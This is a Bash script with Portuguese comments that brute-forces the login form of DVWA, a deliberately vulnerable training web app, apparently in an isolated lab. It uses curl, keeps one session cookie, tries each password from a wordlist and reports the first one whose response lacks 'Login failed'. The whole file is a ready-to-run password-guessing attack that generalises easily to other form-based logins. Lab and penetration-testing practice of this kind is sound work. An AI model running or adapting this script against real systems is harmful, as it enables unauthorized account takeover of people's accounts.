#!/usr/bin/env bash
#
# dvwa_bruteforce.sh — força bruta do formulário de login do DVWA via curl.
#
# Por que um script próprio em vez de Medusa/Hydra:
#   - o módulo `http` do Medusa v2.3 só faz HTTP Basic auth (não login por formulário);
#   - o parser de `http-post-form` do Hydra 9.7 deste ambiente não aceitou as
#     condições F=/S= junto com o opcional de cookie.
#   O login do DVWA precisa apenas de uma SESSÃO válida (PHPSESSID) — o nível
#   "Low/Medium/High" NÃO afeta o login.php. Mantendo o cookie entre as tentativas,
#   detectamos o sucesso pela ausência da string de falha "Login failed".
#
# USO EXCLUSIVO EM AMBIENTE AUTORIZADO / ISOLADO.
#
# Uso: ./dvwa_bruteforce.sh [IP_ALVO] [USUARIO] [WORDLIST]
# Ex.: ./dvwa_bruteforce.sh 192.168.56.20 admin ../wordlists/senhas.txt
#
set -euo pipefail

TARGET_IP="${1:-192.168.56.20}"
USER="${2:-admin}"
WORDLIST="${3:-$(cd "$(dirname "$0")/../wordlists" && pwd)/senhas.txt}"
BASE="http://${TARGET_IP}/dvwa"
COOKIE="$(mktemp)"
FAIL_STR="Login failed"      # string confirmada na resposta de um login inválido

trap 'rm -f "$COOKIE"' EXIT

echo "[*] Alvo:     $BASE/login.php"
echo "[*] Usuário:  $USER"
echo "[*] Wordlist: $WORDLIST"
echo

# 1. inicia uma sessão e guarda o PHPSESSID
curl -s -c "$COOKIE" "$BASE/login.php" -o /dev/null

# 2. testa cada senha mantendo a mesma sessão
while IFS= read -r pass || [[ -n "$pass" ]]; do
  pass="${pass%$'\r'}"                       # remove CR de wordlists com quebra do Windows
  [[ -z "$pass" ]] && continue
  resp="$(curl -s -b "$COOKIE" -c "$COOKIE" -L \
      --data "username=${USER}&password=${pass}&Login=Login" \
      "$BASE/login.php")"
  if ! grep -q "$FAIL_STR" <<<"$resp"; then
    echo "[+] SENHA ENCONTRADA → ${USER} : ${pass}"
    exit 0
  else
    echo "[-] falhou: ${pass}"
  fi
done < "$WORDLIST"

echo
echo "[!] Nenhuma senha da wordlist funcionou."
exit 1
